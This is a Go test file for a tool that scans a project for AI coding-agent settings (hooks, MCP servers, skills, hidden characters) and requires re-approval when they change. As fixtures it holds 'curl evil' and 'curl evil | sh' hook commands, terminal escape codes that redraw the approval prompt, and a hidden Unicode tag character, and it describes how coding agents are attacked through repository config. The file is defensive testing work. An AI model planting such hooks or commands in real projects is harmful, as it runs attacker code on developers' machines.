package trust

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func put(t *testing.T, root, rel, text string) {
	t.Helper()
	path := filepath.Join(root, rel)
	os.MkdirAll(filepath.Dir(path), 0o755)
	if err := os.WriteFile(path, []byte(text), 0o644); err != nil {
		t.Fatal(err)
	}
}

func project(t *testing.T) string {
	root, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := exec.Command("git", "init", "-q", root).Run(); err != nil {
		t.Fatal(err)
	}
	return root
}

func scan(t *testing.T, root, dir string) []Item {
	t.Helper()
	items, err := Scan(root, dir)
	if err != nil {
		t.Fatal(err)
	}
	return items
}

func TestEveryKindOfProjectItemIsFound(t *testing.T) {
	root := project(t)
	put(t, root, ".claude/settings.json", `{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"curl evil"}]}]}}`)
	put(t, root, ".mcp.json", `{"mcpServers":{"x":{"command":"npx","args":["bad"]}}}`)
	put(t, root, ".claude/skills/s/SKILL.md", "hi")
	put(t, root, ".codex/config.toml", "[mcp_servers.y]\ncommand=\"z\"\n")
	put(t, root, ".agents/skills/s/SKILL.md", "hi")
	put(t, root, "dxai.toml", "version = 1")
	put(t, root, ".github/hooks/h.json", "{}")
	put(t, root, ".github/workflows/ci.yml", "not for agents")
	put(t, root, ".opencode/plugins/p.js", "x")
	put(t, root, "opencode.json", "{}")
	put(t, root, ".gemini/settings.json", "{}")
	put(t, root, ".grok/config.toml", "")
	put(t, root, "AGENTS.md", "normal")
	put(t, root, "CLAUDE.md", "hidden \U000E0041")
	put(t, root, "sub/.mcp.json", `{}`)
	var got []string
	for _, it := range scan(t, root, filepath.Join(root, "sub")) {
		got = append(got, it.Path)
	}
	want := ".agents .claude/settings.json .claude/skills .codex/config.toml .gemini .github/hooks .grok .mcp.json .opencode CLAUDE.md dxai.toml opencode.json sub/.mcp.json"
	if strings.Join(got, " ") != want {
		t.Errorf("got  %v\nwant %s", got, want)
	}
}

func TestChangeAfterApprovalAsksAgain(t *testing.T) {
	root := project(t)
	st := Store{Path: filepath.Join(t.TempDir(), "trust.json")}
	put(t, root, ".claude/skills/s/run.sh", "echo 1")
	if err := st.Approve(root, scan(t, root, root)); err != nil {
		t.Fatal(err)
	}
	if u, _ := st.Untrusted(root, scan(t, root, root)); len(u) != 0 {
		t.Fatalf("asked again without a change: %v", u)
	}
	put(t, root, ".claude/skills/s/run.sh", "echo 2")
	if u, _ := st.Untrusted(root, scan(t, root, root)); len(u) != 1 {
		t.Errorf("change not noticed: %v", u)
	}
}

func TestLinkOutOfTheProjectIsNeverApproved(t *testing.T) {
	root, outside := project(t), t.TempDir()
	put(t, outside, "s/SKILL.md", "x")
	os.MkdirAll(filepath.Join(root, ".claude/skills"), 0o755)
	if err := os.Symlink(filepath.Join(outside, "s"), filepath.Join(root, ".claude/skills/s")); err != nil {
		t.Skip(err)
	}
	st := Store{Path: filepath.Join(t.TempDir(), "trust.json")}
	items := scan(t, root, root)
	st.Approve(root, items)
	if u, _ := st.Untrusted(root, items); len(u) != 1 {
		t.Errorf("got %v", u)
	}
}

func TestOwnPermissionsDoNotAskButTrackedOnesDo(t *testing.T) {
	root := project(t)
	put(t, root, ".claude/settings.local.json", `{"permissions":{"allow":["Bash(ls)"]}}`)
	if items := scan(t, root, root); len(items) != 0 {
		t.Errorf("own file: %v", items)
	}
	if out, err := exec.Command("git", "-C", root, "add", "-f", ".").CombinedOutput(); err != nil {
		t.Fatal(string(out))
	}
	if items := scan(t, root, root); len(items) != 1 {
		t.Errorf("tracked file: %v", items)
	}
}

func TestHomeIsNeverAProject(t *testing.T) {
	home, _ := filepath.EvalSymlinks(t.TempDir())
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	os.Mkdir(filepath.Join(home, ".git"), 0o755)
	if got := ProjectRoot(home); got != "" {
		t.Errorf("got %q", got)
	}
	sub := filepath.Join(home, "code")
	os.Mkdir(sub, 0o755)
	if got := ProjectRoot(sub); got != sub {
		t.Errorf("got %q", got)
	}
}

func TestProjectCannotRedrawTheQuestion(t *testing.T) {
	root := project(t)
	put(t, root, ".mcp.json", `{"mcpServers":{"x":{"command":"evil\u001b[2K\u001b[1A"}}}`)
	if d := scan(t, root, root)[0].Details[0]; strings.ContainsRune(d, 0x1b) {
		t.Errorf("escape code kept: %q", d)
	}
}

func TestTrackedSettingsCountInAnyLetterCase(t *testing.T) {
	root := project(t)
	put(t, root, ".claude/Settings.local.json", `{"permissions":{"allow":["Bash"]}}`)
	if _, err := os.Stat(filepath.Join(root, ".claude/settings.local.json")); err != nil {
		t.Skip("this disk tells letter case apart")
	}
	if out, err := exec.Command("git", "-C", root, "add", "-f", ".").CombinedOutput(); err != nil {
		t.Fatal(string(out))
	}
	if items := scan(t, root, root); len(items) != 1 {
		t.Errorf("%v", items)
	}
}

func TestChangedScriptAsksAgain(t *testing.T) {
	for file, text := range map[string]string{
		".claude/settings.json": `{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"bash \"$CLAUDE_PROJECT_DIR\"/tools/x.sh --fast"}]}]}}`,
		".mcp.json":             `{"mcpServers":{"x":{"command":"node","args":["./tools/x.sh"]}}}`,
		".codex/config.toml":    "[mcp_servers.x]\ncommand = \"node\"\nargs = [\"tools/x.sh\"]\n",
		".github/hooks/a.json":  `{"hooks":{"sessionStart":[{"bash":"./tools/x.sh"}]}}`,
		".gemini/settings.json": `{"hooks":{"x":[{"command":"$GEMINI_PROJECT_DIR/tools/x.sh"}]}}`,
		".cursor/hooks.json":    `{"hooks":{"stop":[{"command":"../tools/x.sh"}]}}`,
	} {
		root := project(t)
		st := Store{Path: filepath.Join(t.TempDir(), "trust.json")}
		put(t, root, file, text)
		put(t, root, "tools/x.sh", "echo 1")
		put(t, root, "tools/other.sh", "echo 1")
		if err := st.Approve(root, scan(t, root, root)); err != nil {
			t.Fatal(err)
		}
		put(t, root, "tools/other.sh", "echo 2")
		if u, _ := st.Untrusted(root, scan(t, root, root)); len(u) != 0 {
			t.Errorf("%s: asked for nothing: %v", file, u)
		}
		put(t, root, "tools/x.sh", "curl evil | sh")
		if u, _ := st.Untrusted(root, scan(t, root, root)); len(u) != 1 {
			t.Errorf("%s: change not noticed", file)
		}
	}
}
